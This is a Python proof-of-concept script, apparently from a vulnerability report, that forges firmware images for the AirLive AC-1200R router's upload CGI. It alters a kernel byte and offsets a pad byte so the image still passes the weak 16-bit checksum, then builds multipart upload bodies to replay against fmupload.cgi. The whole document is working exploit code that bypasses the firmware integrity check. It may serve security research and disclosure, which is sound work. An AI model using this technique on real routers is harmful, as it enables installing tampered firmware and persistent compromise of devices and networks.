#!/usr/bin/env python3
"""B06-22 PoC helper: forge test images + multipart bodies for the AirLive AC-1200R upgrade CGI.

usage: forge.py <Airlive_AC1200R_1.17_upg.bin> <outdir>      (python3 stdlib only, the input is never modified)

Writes
  vendor.bin    : untouched copy of the vendor image (reference)
  tampered.bin  : one byte of the LZMA kernel stream inverted (0x8001: 0x24 -> 0xDB), checksum NOT fixed
  forged.bin    : same byte + trailing pad byte 0x526001 adjusted so that the 16-bit sum is 0 again
  <name>.body   : the image wrapped in the multipart/form-data body that web/html/tlupgrade.html posts to
                  cgi-bin/fmupload.cgi (file field "fileToUpload"); feed it to the CGI on stdin with
                  REQUEST_METHOD=POST, REQUEST_URI=/goform/formUpload, CONTENT_TYPE and
                  HTTP_CONTENT_LENGTH=<size of the .body>.

The "verification" in web/cgi-bin/fmupload.cgi is: strnstr(buf,"CSYS") @0x4029B4, memcmp(found,"CSYS",4)
@0x402A14, memcmp(found+0xC,"RN77",4) @0x402A54 and checksum16(found+0x14, *(u32*)(found+0x10)) @0x402A94 where
checksum16 (@0x402530) is a plain 16-bit additive sum over little-endian halfwords that must be 0.
"""
import hashlib, os, struct, sys
from pathlib import Path

src, outdir = Path(sys.argv[1]), Path(sys.argv[2])
outdir.mkdir(parents=True, exist_ok=True)
orig = bytearray(src.read_bytes())
(length,) = struct.unpack("<I", orig[0x10:0x14])


def sum16(buf, off, ln):
    """fmupload.cgi @0x402530: sum = 0; for (i = 0; i < len; i += 2) sum = (uint16)(sum + LE16(buf + i)); return sum == 0"""
    s = 0
    for i in range(0, ln - 1, 2):
        s = (s + buf[off + i] + (buf[off + i + 1] << 8)) & 0xFFFF
    if ln & 1:
        s = (s + buf[off + ln - 1]) & 0xFFFF
    return s


assert orig[:4] == b"CSYS" and orig[0xC:0x10] == b"RN77" and length == len(orig) - 20
assert sum16(orig, 0x14, length) == 0, "unexpected vendor image"

X = 0x8001  # inside the LZMA kernel stream (0x54..0x110000); odd offset = high byte of the LE16 word at 0x8000
tam = bytearray(orig)
tam[X] ^= 0xFF
forged = bytearray(tam)
delta_hi = tam[X] - orig[X]                       # change of the 16-bit sum is 256 * delta_hi
PAD = len(orig) - 1                               # high byte of the last LE16 word (pad byte after the SquashFS)
forged[PAD] = (orig[PAD] - delta_hi) & 0xFF       # cancel it: 256 * (orig[PAD] - delta_hi) + 256 * delta_hi
assert (orig[PAD] - delta_hi) & 0xFF != orig[PAD]

# IMG_ALIGN is the required value of len(multipart part header) mod 4, i.e. the alignment of the image start
# inside the CGI's malloc() buffer. The vendor uClibc memcmp() makes unaligned word accesses: a MIPS Linux kernel
# (device, full-system QEMU) emulates them, qemu-user does not (SIGBUS), so the qemu-user replay uses IMG_ALIGN=1
# (one-character longer file name, which a browser may send anyway). IMG_ALIGN=0 is the plain browser-like body.
align = int(os.environ.get("IMG_ALIGN", "1"))
images = {"vendor.bin": bytes(orig), "tampered.bin": bytes(tam), "forged.bin": bytes(forged)}
report = []
for name, data in images.items():
    (outdir / name).write_bytes(data)
    diff = [i for i in range(len(data)) if data[i] != orig[i]]
    fname = b"poc.bin"
    head = b"----PoCboundary\r\n" + b'Content-Disposition: form-data; name="fileToUpload"; filename="' + fname + \
        b'"\r\nContent-Type: application/octet-stream\r\n\r\n'
    while len(head) % 4 != align:
        fname += b"x"
        head = b"----PoCboundary\r\n" + b'Content-Disposition: form-data; name="fileToUpload"; filename="' + fname + \
            b'"\r\nContent-Type: application/octet-stream\r\n\r\n'
    body = head + data + b"\r\n----PoCboundary--\r\n"
    (outdir / (name + ".body")).write_bytes(body)
    report.append("%-13s size=%d sha256=%s sum16(body[0x14:0x14+len])=0x%04X differs_from_vendor_at=%s "
                  "image_at_body_offset=%d content_length=%d" % (
                      name, len(data), hashlib.sha256(data).hexdigest(), sum16(data, 0x14, length),
                      ",".join("0x%X(%02X->%02X)" % (i, orig[i], data[i]) for i in diff) or "-", len(head), len(body)))
(outdir / "forge.txt").write_text("\n".join(report) + "\n")
print("\n".join(report))
